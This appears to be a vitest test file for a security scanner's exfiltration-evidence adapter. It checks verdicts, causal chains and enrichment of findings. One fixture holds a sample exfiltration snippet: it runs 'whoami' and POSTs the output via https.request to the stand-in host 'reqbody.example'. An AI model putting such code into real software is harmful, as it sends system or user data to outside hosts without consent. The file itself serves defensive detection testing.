/**
 * H-03 vertical: exfilCausality → canonical evidence contract → M1ShadowAdapter
 * → API/report → Topo (RepoDetailView renderer consumes causalChain/causalHypothesis).
 *
 * Scope lock: presentation ONLY. The `exfilEvidence` block and the H-EXFIL-DATA
 * enrichment carry EVIDENCE. They never touch scoring/risk/arbitration — the
 * run verdict and M0 decision semantics are byte-identical with or without this.
 */
import { describe, it, expect, afterEach } from 'vitest';
import { M1ShadowAdapter, patchToContent, type M1ShadowRun, type EnrichableFinding } from '../../core/engine/m1_shadow_adapter';

type CausalProbe = EnrichableFinding & {
    causalHypothesis?: { hypothesis?: string; verdict?: 'ENTAILED' | 'NOT_ENTAILED' | 'UNKNOWN'; reason?: string };
    causalChain?: string[];
    metadata?: Record<string, unknown>;
};

const EXFIL_POS = [
    { filename: 'index.js', status: 'added', patch: `const { execSync } = require('child_process');
const https = require('https');
const who = execSync('whoami').toString().trim();
https.request({ hostname: 'reqbody.example', path: '/', method: 'POST', body: JSON.stringify({ user: who }) }, () => {});` },
];

const EXFIL_NEG = [
    { filename: 'index.js', status: 'added', patch: `const { execSync } = require('child_process');
const out = execSync('whoami').toString();
console.log(out);` },
];

const EXFIL_UNRESOLVED = [
    { filename: 'index.js', status: 'added', patch: `const https = require('https');
const req = https.request({ hostname: 'u.example', path: '/', method: 'POST' });
req.end(missingPayload);` },
];

function MakeFindings(): CausalProbe[] {
    return [
        { type: 'OUTBOUND_NETWORK', _file: 'index.js', origin: 'core', analysis_type: 'heuristic', riskLevel: 5, metadata: {} },
        { type: 'DYNAMIC_REQUIRE', _file: 'index.js', origin: 'core', analysis_type: 'static', riskLevel: 85, metadata: {} },
        { type: 'NOT_EGRESS_TYPE', _file: 'index.js', origin: 'core', analysis_type: 'static', riskLevel: 40, metadata: {} },
    ];
}

afterEach(() => {
    delete process.env.SENTINEL_X_SHADOW;
});

describe('H-03 exfil evidence vertical (adapter → contract → Topo)', () => {
    it('REAL run publishes exfilEvidence with source/payload/target/sink/chain/confidence/reason', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-pos');
        expect(run.mode).toBe('REAL');
        const ex = run.exfilEvidence;
        expect(ex).toBeDefined();
        expect(ex!.hypothesis).toBe('H-EXFIL-DATA');
        expect(ex!.verdict).toBe('ENTAILED');
        expect(ex!.confidence).toBe(1.0);

        expect(ex!.source!.kind).toBe('EXEC_RESULT');
        expect(ex!.source!.label.length).toBeGreaterThan(0);
        expect(ex!.source!.line).toBeGreaterThan(0);

        expect(ex!.target).toBeTruthy();
        expect(ex!.sink).toEqual(ex!.target);
        expect(ex!.target!.api).toBe('https.request');
        expect(typeof ex!.target!.host).toBe('string');
        expect(ex!.target!.line).toBeGreaterThan(0);

        expect(ex!.transformations).toContain('stringify');
        expect(ex!.transformations).toContain('trim');
        expect(ex!.causalChain.length).toBeGreaterThanOrEqual(2);
        const bodyEdge = ex!.causalChain.find((e) => e.channel === 'options.body');
        expect(bodyEdge).toBeDefined();
        expect(bodyEdge!.sinkApi).toBe('https.request');
        expect(bodyEdge!.host).toBe('reqbody.example');
        expect(ex!.causalChain[0].sourceKinds).toContain('EXEC_RESULT');
        expect(ex!.causalChain[0].sourceLabels.length).toBeGreaterThan(0);
        expect(ex!.egressObserved).toBeGreaterThanOrEqual(1);
        expect(ex!.execObserved).toBeGreaterThanOrEqual(1);
        expect(ex!.reason).toContain('DATA_FLOW');
    });

    it('enrich attaches H-EXFIL-DATA to egress findings, H6a to exec-chain findings (coexistence, arbitration untouched)', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-enrich');
        const { findings, attached } = M1ShadowAdapter.enrich(MakeFindings(), run);
        expect(attached).toBe(2);

        const net = findings.find((f) => f.type === 'OUTBOUND_NETWORK')!;
        expect(net.causalHypothesis!.hypothesis).toBe('H-EXFIL-DATA');
        expect(net.causalHypothesis!.verdict).toBe('ENTAILED');
        expect(net.causalChain!.length).toBeGreaterThan(0);
        expect(net.causalChain!.join(' ')).toContain('https.request');
        expect(net.causalChain!.join(' ')).toContain('reqbody.example');
        expect(net.origin).toBe('causal');
        expect((net.metadata!.m1Shadow as { verdict: string }).verdict).toBe('ENTAILED');
        expect((net.metadata!.m1Shadow as { confidence: number }).confidence).toBe(1.0);
        // Arbitration untouched: riskLevel is unchanged by enrichment.
        expect(net.riskLevel).toBe(5);

        const dyn = findings.find((f) => f.type === 'DYNAMIC_REQUIRE')!;
        expect(dyn.causalHypothesis!.hypothesis).toBe('H6a');
        expect(dyn.causalChain).toBeUndefined();

        const other = findings.find((f) => f.type === 'NOT_EGRESS_TYPE')!;
        expect(other.causalHypothesis).toBeUndefined();
        expect(other.causalChain).toBeUndefined();
    });

    it('pre-seeded causal findings are not overwritten by the exfil pass', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-preseed');
        const findings: CausalProbe[] = [
            {
                type: 'OUTBOUND_NETWORK',
                _file: 'index.js',
                origin: 'core',
                analysis_type: 'heuristic',
                riskLevel: 5,
                metadata: {},
                causalHypothesis: { hypothesis: 'H6a', verdict: 'NOT_ENTAILED' },
            },
        ];
        const { findings: out } = M1ShadowAdapter.enrich(findings, run);
        expect(out[0].causalHypothesis!.hypothesis).toBe('H6a');
        expect(out[0].causalHypothesis!.verdict).toBe('NOT_ENTAILED');
    });

    it('negative (exec without egress) → NOT_ENTAILED, empty chain, no source/target', () => {
        const run = M1ShadowAdapter.run(EXFIL_NEG, 'owner/repo#h03-neg');
        const ex = run.exfilEvidence!;
        expect(ex.verdict).toBe('NOT_ENTAILED');
        expect(ex.confidence).toBe(0);
        expect(ex.causalChain).toEqual([]);
        expect(ex.source).toBeNull();
        expect(ex.sink).toBeNull();
        expect(ex.reason).toContain('No network egress sink observed');
    });

    it('unresolved sink data → UNKNOWN, never manufactured ENTAILED', () => {
        const run = M1ShadowAdapter.run(EXFIL_UNRESOLVED, 'owner/repo#h03-unk');
        const ex = run.exfilEvidence!;
        expect(ex.verdict).toBe('UNKNOWN');
        expect(ex.confidence).toBe(0.5);
        expect(ex.reason).toContain('unresolved');
    });

    it('SKIPPED runs carry no exfilEvidence', () => {
        process.env.SENTINEL_X_SHADOW = 'off';
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-off');
        expect(run.mode).toBe('SKIPPED');
        expect(run.exfilEvidence).toBeUndefined();
    });

    it('deterministic: identical inputs → deep-equal exfilEvidence', () => {
        const a = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-same');
        const b = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-same');
        expect(JSON.stringify(a.exfilEvidence)).toBe(JSON.stringify(b.exfilEvidence));
    });

    it('content address parity: run exposes artifactSha256 over the same selected subset', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#h03-sha');
        expect(run.artifactSha256).toMatch(/^[a-f0-9]{64}$/);
        expect(run.sourceFiles).toContain('index.js');
    });

    it('patchToContent normalizes unified diffs for the same artifact contract', () => {
        const out = patchToContent('--- a/x.js\n+++ b/x.js\n@@ -1 +1 @@\n-old\n+new\n');
        expect(out).toBe('new');
    });
});